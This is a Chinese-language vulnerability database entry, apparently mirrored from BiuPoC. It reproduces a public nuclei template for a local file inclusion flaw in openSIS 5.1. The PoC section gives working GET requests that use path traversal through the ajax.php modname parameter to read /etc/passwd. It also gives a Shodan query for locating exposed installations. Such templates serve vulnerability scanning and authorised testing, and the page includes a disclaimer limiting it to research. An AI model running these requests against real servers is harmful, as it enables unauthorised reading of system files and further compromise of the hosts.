---
title: 'opensis-lfi: openSIS 5.1 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: os4ed
product: openSIS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/opensis-lfi.yaml
biupoc_url: https://poc.biu.life/ti/H09dQ7O32zlGb0OATpHBZWcRVfvWliUHH5Mz_boy3DFHK0L81IpIoIqR0pvwAUE6U9yW9vqEsycY3U0cFNEuwWa6Cbv9
references:
- https://www.exploit-db.com/exploits/38039
- https://www.nmmapper.com/st/exploitdetails/38039/36862/opensis-51-ajaxphp-local-file-inclusion/
- https://www.exploit-db.com/search?q=opensis
- https://github.com/hangmansROP/proof-of-concepts/blob/master/CVE-2020-1082-opensis-lfi.py
- https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/main/http/cves/2023/CVE-2023-38879.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.4.4
---

# opensis-lfi: openSIS 5.1 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/H09dQ7O32zlGb0OATpHBZWcRVfvWliUHH5Mz_boy3DFHK0L81IpIoIqR0pvwAUE6U9yW9vqEsycY3U0cFNEuwWa6Cbv9) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：openSIS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

openSIS 5.1 is vulnerable to local file inclusion and allows attackers to obtain potentially sensitive information by executing arbitrary local scripts in the context of the web server process. This may allow the attacker to compromise the application and computer; other attacks are also possible.

## PoC

```yaml
id: opensis-lfi

info:
  name: openSIS 5.1 - Local File Inclusion
  author: pikpikcu
  severity: high
  description: openSIS 5.1 is vulnerable to local file inclusion and allows attackers to obtain potentially sensitive information by executing arbitrary local scripts in the context of the web server process. This may allow the attacker to compromise the application and computer; other attacks are also possible.
  reference:
    - https://www.exploit-db.com/exploits/38039
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
    cpe: cpe:2.3:a:os4ed:opensis:*:*:*:*:*:*:*:*
  metadata:
    max-request: 2
    shodan-query: http.title:"openSIS"
    product: opensis
    vendor: os4ed
  tags: opensis,lfi,edb,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/opensis/ajax.php?modname=misc/../../../../../../../../../../../../../etc/passwd&bypass=Transcripts.php"
      - "{{BaseURL}}/ajax.php?modname=misc/../../../../../../../../../../../../../etc/passwd&bypass=Transcripts.php"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:[x*]:0:0"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100d6798db3e3137081a66706001477081a41343e9e03f3354b8e791b52f8c2989c02202eca0f7d602436276595438df94e9a836ce1154c81dde34e1a66c448b820f5b2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_opensis-lfi-opensis-5-1-local-file-inclusion.yaml`](../../pocs/2025/2025_opensis-lfi-opensis-5-1-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/opensis-lfi.yaml
- https://www.exploit-db.com/exploits/38039
- https://www.nmmapper.com/st/exploitdetails/38039/36862/opensis-51-ajaxphp-local-file-inclusion/
- https://www.exploit-db.com/search?q=opensis
- https://github.com/hangmansROP/proof-of-concepts/blob/master/CVE-2020-1082-opensis-lfi.py
- https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/main/http/cves/2023/CVE-2023-38879.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.4.4
